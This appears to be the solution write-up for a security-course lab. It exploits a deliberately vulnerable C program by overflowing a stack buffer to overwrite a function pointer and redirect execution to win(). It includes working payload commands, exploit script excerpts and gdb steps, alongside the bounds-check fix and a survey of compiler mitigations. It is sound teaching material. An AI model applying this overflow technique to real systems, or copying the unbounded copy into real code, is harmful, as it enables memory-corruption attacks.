# Solution — Lab 04.1 Stack buffer overflow → function-pointer overwrite → win()

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps first, especially finding the offset and watching the hijack in `gdb`.
>
> **Time to follow along:** 30–50 minutes.
> **Where to run it:** everything runs from `modules/04-memory-corruption/labs/stack-overflow/`. Needs `gcc`. Binaries build to `/tmp/`.
>
> **On macOS (Apple Silicon or Intel):** this is an x86-64 lab — it relies on `-no-pie` fixed addresses, the System V calling convention, and ELF mitigations. Run it in the x86-64 Linux lab container: from the repo root run `make lab-shell`, then `cd /book/modules/04-memory-corruption/labs/stack-overflow`. Full setup (OrbStack/Rosetta, `checksec`, troubleshooting) is in `00-setup/macos.md`.

---

## 1. The bug in one paragraph

`vulnerable/vuln.c` reads a 4-byte little-endian length, then copies that many bytes into a 64-byte stack buffer **with no bound check**: `memcpy(r.buf, tmp, got)` where `got` can exceed 64. The buffer lives in a `struct record` immediately followed by a function pointer `handler`, so the overflow writes *upward* from `buf[0]` straight into `handler`. The program calls `r.handler()` right after the read, so by sending `[len=72][64 bytes of filler][8-byte address of win]` we overwrite `handler` with the address of `win()` — a function the program never calls — and hijack control flow. Because the binary is built `-no-pie`, `win()` sits at a fixed address (the program even prints it), so the exploit is deterministic with no ROP and no stack address needed.

---

## 2. Background you need

Read the **Module 04 README** and the "frame and calling convention" section of LAB.md. What matters here:

- **x86-64 System V:** `call` pushes an 8-byte return address; the callee pushes `rbp`; locals live below. The struct is laid out `buf[64]` then `handler` (higher address), so a linear overflow reaches `handler` *before* it would reach the saved return address.
- **Little-endian:** `0x401270` is the bytes `70 12 40 00 00 00 00 00`. Trailing zeros are fine because the record is fixed-length (no NUL terminator to truncate it).
- **Why the function pointer, not the return address?** The adjacent pointer is used *before* the function returns, so you reach it without defeating a stack canary (which sits higher, guarding the return address). It's the cleanest way to see control-flow hijacking.

```
 high ┌───────────────────────┐
      │ saved return address  │   (canary would guard here)
      │ saved rbp             │
      │ r.handler (8 bytes)   │ ◀── overwrite target (&win)
      │ r.buf[63..0]          │ ◀── overflow starts at buf[0], writes upward
 low  └───────────────────────┘
```

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/04-memory-corruption/labs/stack-overflow
```

### Step 1 — Build and run normally

```bash
gcc -O0 -g -fno-stack-protector -no-pie -o /tmp/vuln vulnerable/vuln.c
printf '\x04\x00\x00\x00AAAA' | /tmp/vuln
```

Real output:

```
[main] win() is at 0x401270
[read_record] read 4 bytes; handler = 0x401256
[handler] record processed normally
[main] done
```

`\x04\x00\x00\x00` is the length (4), followed by `AAAA`. The handler is `normal_handler` at `0x401256`, and `win()` is at the fixed address `0x401270`. That printed `win()` address is our "info leak."

### Step 2 — The offset

The buffer is 64 bytes and `handler` is immediately after it, so the payload is **64 bytes of filler, then 8 bytes of address**. The length prefix must be `64 + 8 = 72`. (In a real target you'd find the offset with a cyclic pattern — `pwntools cyclic 200`, crash, read the fault address, `cyclic -l`.)

### Step 3 — Fire the exploit

```bash
python3 exploit/exploit.py /tmp/vuln
```

Real output:

```
[*] win() = 0x401270
[main] win() is at 0x401270
[read_record] read 72 bytes; handler = 0x401270
[win] control-flow hijacked: this function was never supposed to run
WIN
SHELL_UID=0
EXPLOIT SUCCEEDED: reached win() by overwriting the function pointer
```

**What it means.** `handler` is now `0x401270` — the address of `win()`, not `normal_handler`. When the program did `r.handler()` it jumped into `win()`, which printed `WIN` and even launched a shell (`SHELL_UID=0`). Under the hood:

```
 before overflow:                  after sending [72][64*'A'][&win]:
   buf = "........"                   buf = "AAAA...AAAA"  (64 bytes)
   handler = 0x401256 (normal)        handler = 0x401270  (win)  ← overwritten
                                                 │
   r.handler()  ── calls normal       r.handler()  ── calls win()  ✗ hijacked
```

### Step 4 — (optional) watch it in gdb

```bash
gdb /tmp/vuln
(gdb) break read_record
(gdb) run < <(python3 -c "import struct,sys; sys.stdout.buffer.write(struct.pack('<I',72)+b'A'*64+struct.pack('<Q',0x401270))")
```

Step to the `call` through `r.handler` and confirm the target is `win`.

---

## 4. The exploit, explained line by line

`exploit/exploit.py` runs the program twice. First, a probe to read the fixed `win()` address out of the banner:

```python
probe = subprocess.run([binary], input=struct.pack("<I", 0), capture_output=True, timeout=10)
m = re.search(rb"win\(\) is at (0x[0-9a-fA-F]+)", probe.stdout)
win = int(m.group(1), 16)
```

Then it builds the length-prefixed payload — the whole attack in two lines:

```python
filler = b"A" * 64                                          # exactly fills buf[64]
payload = struct.pack("<I", len(filler) + 8) + filler + struct.pack("<Q", win)
#          └ len = 72 (LE uint32) ┘          └ 64 'A' ┘   └ &win (LE uint64) ┘
```

`struct.pack("<I", 72)` is the 4-byte length the program reads first; `struct.pack("<Q", win)` is the 8-byte little-endian address that lands exactly on `handler`. Success is detected by the `WIN` marker that only `win()` prints:

```python
if "WIN" in text:
    print("EXPLOIT SUCCEEDED: reached win() by overwriting the function pointer")
```

---

## 5. The fix, explained

**Source fix** — clamp the length before copying. Vulnerable vs patched:

```c
/* vulnerable/vuln.c */                         /* patched/vuln.c */
char *tmp = malloc(len ? len : 1);              if (len > sizeof r.buf) {
size_t got = fread(tmp, 1, len, stdin);             fprintf(stderr, "... too long ...");
memcpy(r.buf, tmp, got);   // got can exceed 64      return;                 // FIX: reject
                                                }
                                                size_t got = fread(r.buf, 1, len, stdin);
                                                                            // bounded by len <= 64
```

No write ever exceeds `sizeof r.buf`, so `handler` is never touched. That alone kills the exploit.

**Compile-time mitigations** are independent layers, each stopping a *different* overflow (the patched build turns them all on: `-fstack-protector-strong -D_FORTIFY_SOURCE=2 -fPIE -pie -Wl,-z,relro,-z,now`):

| Mitigation | What it stops | Note |
|---|---|---|
| Stack canary | A linear overflow reaching the **saved return address** trips `__stack_chk_fail` | Does *not* protect the struct's function pointer below it — hence the source fix matters |
| NX/DEP | Can't execute shellcode on the stack; forces code-reuse (ret2libc/ROP) | On by default |
| PIE + ASLR | `win()`/libc get a random base each run, so a hardcoded address fails | See the demo below |
| RELRO + BIND_NOW | GOT is read-only after startup, removing a common overwrite target | |
| `_FORTIFY_SOURCE=2` | Compile/runtime bounds checks on `memcpy`, `sprintf`, … | |

You can *see* ASLR working in the test output below: the patched binary (PIE) prints a **different** `win()` address on the probe run (`0x56302cc8d360`) than on the exploit run (`0x557163aba360`). A hardcoded address couldn't possibly hit.

**What the patch does NOT cover.** Logic bugs, overflows the compiler can't bound-check, and the fact that mitigations are probabilistic/bypassable (canary leaks, ASLR leaks, partial overwrites). The real fix is memory safety.

---

## 6. Verify

```bash
bash test.sh
```

Real output:

```
== checksec-ish ==
  .../vuln:
    stack: NX
    type:  no-PIE
    canary: no
  .../patched:
    stack: NX
    type:  PIE
    canary: yes
== vulnerable ==
[read_record] read 72 bytes; handler = 0x401270
WIN
SHELL_UID=0
EXPLOIT SUCCEEDED: reached win() by overwriting the function pointer
== patched ==
  [*] win() = 0x56302cc8d360
  [main] win() is at 0x557163aba360       ← different address: ASLR
  [main] done
  EXPLOIT FAILED (exit 0); stderr:
  [read_record] record too long (72 > 64), refusing
PASS
```

Exit code 0. Note the patched binary *refuses* the over-long record (source fix) **and** has canary + PIE on (defense in depth).

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `exec format error` | You're on ARM64 (Apple Silicon) Linux | Use `make lab-shell` for x86-64; see `00-setup/macos.md` |
| Exploit fails on the "vulnerable" binary | You built with the canary or PIE on | Build exactly `-fno-stack-protector -no-pie` |
| `win()` address not found | You redirected/ate the banner | Let the probe read stdout; don't filter `[main]` lines |
| Overflow crashes with SIGSEGV instead of reaching win | Wrong length (off-by-N) or address byte order | Length must be 72; address is little-endian (`struct.pack("<Q", win)`) |
| Patched build still "succeeds" | You ran the vulnerable binary by mistake | Confirm `canary: yes` / `type: PIE` in the checksec block |
| gdb shows a different layout | Compiler reordered things at `-O2` | Build the vulnerable one at `-O0` as the setup says |

---

## 8. Check your understanding

<details><summary>1. Why overwrite the adjacent function pointer instead of the saved return address?</summary>

The function pointer sits immediately after the buffer and is called *before* the function returns, so a linear overflow reaches and uses it without ever touching the saved return address — which means a stack canary (sitting higher, guarding the return address) never gets a chance to fire. Overwriting the return address also works, but you'd first have to leak and preserve the canary.
</details>

<details><summary>2. Why is the exploit deterministic here, and what would break that?</summary>

The binary is `-no-pie`, so `win()` lives at a fixed virtual address every run (and the program even prints it). Turning on PIE + ASLR randomizes that base each run, so a hardcoded address fails — you'd need an info leak to compute the live address first. The test output shows the patched (PIE) binary printing two different `win()` addresses.
</details>

<details><summary>3. The payload ends in zero bytes (the high bytes of the address). Why doesn't that truncate the copy?</summary>

Because the record is **length-prefixed**, not NUL-terminated. The program copies exactly `len` bytes regardless of content. In a `strcpy`-based overflow, a NUL in the address would end the copy early — which is why those exploits need different techniques.
</details>

<details><summary>4. The source fix clamps the length. Why bother with the compiler mitigations too?</summary>

Defense in depth. The source fix removes *this* bug, but the mitigations catch *different, future* overflows: the canary detects return-address smashes, NX blocks stack shellcode, PIE/ASLR break hardcoded addresses, RELRO protects the GOT, FORTIFY adds bounds checks. No single one is sufficient (each is bypassable), but together they raise the cost sharply.
</details>

<details><summary>5. A stack canary is enabled. Would it have stopped *this* exploit on its own?</summary>

No. The canary guards the saved return address, which sits *above* the struct's function pointer. This exploit overwrites only the function pointer (below the canary) and triggers the hijack via `r.handler()` before any `ret`, so the canary is never checked. That's precisely why the source bounds-check is the essential fix.
</details>
